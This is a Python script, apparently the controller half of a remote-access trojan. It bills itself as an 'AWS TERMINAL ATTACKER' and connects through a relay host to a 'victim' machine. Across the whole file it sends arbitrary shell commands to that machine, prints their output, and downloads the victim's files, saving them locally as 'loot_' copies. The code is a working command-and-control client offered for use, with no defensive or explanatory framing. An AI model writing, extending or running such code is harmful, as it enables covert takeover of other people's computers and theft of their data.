import socket
import os

AWS_IP = ".."   # 🔥 your AWS IP
PORT = 49852  # ✅ TERMINAL VIEWER PORT
SECRET = b"......"

print("="*50)
print("[+] AWS TERMINAL ATTACKER")
print("="*50)

conn = socket.socket()
conn.connect((AWS_IP, PORT))

# 🔐 Auth
conn.send(SECRET)
if conn.recv(1024) != b"AUTH_OK":
    print("[-] Auth failed")
    exit()

print("[+] Connected to victim via AWS\n")

while True:
    try:
        cmd = input("> ").strip()

        if cmd.lower() in ["exit", "quit"]:
            break

        # 🔥 SEND COMMAND (length + data)
        data = cmd.encode()
        conn.sendall(len(data).to_bytes(4, 'big') + data)

        # 🔥 RECEIVE RESPONSE LENGTH (4 bytes)
        prefix = conn.recv(4)
        if not prefix:
            print("[!] Connection lost")
            break

        length = int.from_bytes(prefix, 'big')

        # 🔥 RECEIVE FULL DATA
        result = b''
        while len(result) < length:
            chunk = conn.recv(4096)
            if not chunk:
                break
            result += chunk

        # 🔥 HANDLE DOWNLOAD
        if cmd.lower().startswith("download "):
            filename = cmd.split(" ", 1)[1].split("\\")[-1].split("/")[-1]

            # ✅ Cross-platform safe path
            save_dir = os.path.expanduser("~/Downloads")
            os.makedirs(save_dir, exist_ok=True)

            save_path = os.path.join(save_dir, f"loot_{filename}")

            with open(save_path, "wb") as f:
                f.write(result)

            print(f"[+] File saved: {save_path}")

        else:
            print(result.decode(errors="ignore"))

    except Exception as e:
        print("Error:", e)
        break

conn.close()
print("[+] Session ended")